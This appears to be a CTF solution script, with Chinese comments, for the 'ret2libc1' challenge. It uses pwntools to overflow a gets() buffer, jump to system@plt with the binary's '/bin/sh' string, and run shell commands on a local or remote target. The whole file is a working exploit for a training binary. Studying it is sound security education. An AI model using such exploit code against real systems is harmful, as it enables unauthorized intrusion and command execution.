#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc1 —— 调用程序中已有的 system@plt，参数用 .rodata 里的 "/bin/sh"。

赛题条件（32 位 / 动态链接 / Partial RELRO / 无 Canary / NX / 无 PIE）：
    main() gets 溢出；secure() 中调用了 system("shell!?")，因此二进制里有
    system@plt（0x8048460）；同时 .rodata 里存在 "/bin/sh"（0x8048720）。

cdecl 调用约定（IA-32）：
    ret 之后栈顶依次是 [返回地址][参数1][参数2]...
    所以 system@plt 后面要先放一个假的返回地址，再放 "/bin/sh"。

运行前提：python3 + pwntools；32 位运行库。
用法：python3 exp_ret2libc1.py
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "ret2libc1"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)  # 等待目标真正进入 shell，避免把后续命令送进上一次 gets 的缓冲区
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    system_plt = elf.plt["system"]
    bin_sh = next(elf.search(b"/bin/sh"))
    log.info(f"system@plt = {hex(system_plt)}   '/bin/sh' = {hex(bin_sh)}")

    payload = flat(
        b"A" * OFFSET,
        system_plt,     # 覆盖返回地址：直接跳到 system@plt
        0xDEADBEEF,     # system 的假返回地址（system 正常情况下不会返回）
        bin_sh,         # system 的参数 1
    )
    assert b"\n" not in payload

    io = start()
    io.recvuntil(b"RET2LIBC >_<")
    io.sendline(payload)
    get_shell(io)


if __name__ == "__main__":
    main()
